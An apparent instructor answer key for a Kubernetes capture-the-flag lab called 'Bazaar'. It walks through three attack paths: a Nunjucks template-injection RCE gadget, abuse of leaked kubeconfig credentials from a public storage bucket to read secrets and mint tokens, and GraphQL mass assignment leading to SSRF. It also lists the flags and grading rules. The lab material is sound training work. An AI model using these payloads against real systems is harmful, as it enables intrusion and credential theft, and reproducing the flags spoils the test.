# Bazaar — instructor solution guide

Spoilers. Reference solution for operators/graders. Self-contained, disposable
target; everything happens inside the learner's own ephemeral cluster. Three
**independent** footholds, any one sufficient; all converge on the payments
crown jewel, and most reach cluster-admin.

Surfaces (loopback NodePorts): storefront `:30080` (A), vendor-api `:30081` (C),
minio `:30082` (B).

---

## PATH A — AppSec: SSTI → RCE → cluster

The seller store-theme is rendered with `nunjucks.renderString` unsandboxed.

Confirm: `POST /seller/<store>/theme {"template":"{{7*7}}"}` then `GET
/store/<store>` returns `49`. Escalate to RCE with the standard Nunjucks gadget:

```
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

That runs as **root** in the `storefront` pod. The pod's `storefront-sa` can
`get secrets` (read the payments Secret directly → crown jewel) and
`create pods`/`pods/exec` → schedule a privileged / hostPath pod and break out to
the node for cluster-admin.

➜ `foothold-a` `BAZAAR{ssti_store_theme_rce}` · reaches `crown-jewel` + `cluster-admin`.

## PATH B — Cloud/supply-chain: public bucket → leaked creds → cluster

The `assets` MinIO bucket is set anonymous-public. List/download it with no auth:

```
GET http://<host>:30082/bazaar-assets/ci/.env          # flag + recon
GET http://<host>:30082/bazaar-assets/ci/kubeconfig    # leaked CI deploy creds
```

`ci/.env` carries `foothold-b` and points at the internal registry; `ci/kubeconfig`
is a working kubeconfig bound to `pathb-sa`. Use it directly:

```
KUBECONFIG=./kubeconfig kubectl get secrets -A            # read payments Secret -> crown jewel
KUBECONFIG=./kubeconfig kubectl create token <priv-sa>    # TokenRequest abuse -> cluster-admin
```

Alt escalation: the `.env` also reveals the internal registry (`registry:5000`,
no auth) — push a poisoned image for a secondary supply-chain pivot.

➜ `foothold-b` `BAZAAR{public_bucket_deploy_token}` · reaches `crown-jewel` + `cluster-admin`.

## PATH C — API/authz: GraphQL mass assignment → admin → SSRF → crown jewel

Introspection is on; discover the schema (`{__schema{...}}`) and find `diagnostics`.

```
mutation{register(email:"x@y.z",password:"p")}
mutation{login(email:"x@y.z",password:"p")}            # -> x-token
# mass assignment: patch is merged wholesale onto your user record
mutation{updateProfile(patch:"{\"isPlatformAdmin\":true}"){isPlatformAdmin}}
# now the admin-only SSRF resolver is unlocked; hit the ClusterIP-only payments svc
{diagnostics(url:"http://payments:7000/internal/keys")}
```

The last call returns the live key.

➜ `foothold-c` `BAZAAR{graphql_mass_assignment_admin}` · reaches `crown-jewel`.
Path C is SSRF-only (no shell/token), so it does not by itself reach cluster-admin
— that is intentional; completion needs only (any foothold) + crown-jewel.

---

## Convergence & scoring
- **crown-jewel** (`BAZAAR{payments_live_key_leaked}`, score by submitting the
  leaked `sk_live_...` value) — reachable from all three paths.
- **cluster-admin** (mastery bonus) — the checker requires a *write* no landing SA
  can do: create `kube-system/bazaar-pwned` with `session=<SESSION_ID>`, provable
  only after real escalation. Reachable from A and B.

```
kubectl create configmap bazaar-pwned -n kube-system --from-literal=session=<SESSION_ID>
```

Completion rule (in lab.yaml): `count(foothold-*) >= 1 AND crown-jewel`.

## Reset & cleanup
`lifecycle.reset` redeploys + re-runs the seed Job; `lifecycle.destroy` deletes
the kind cluster.
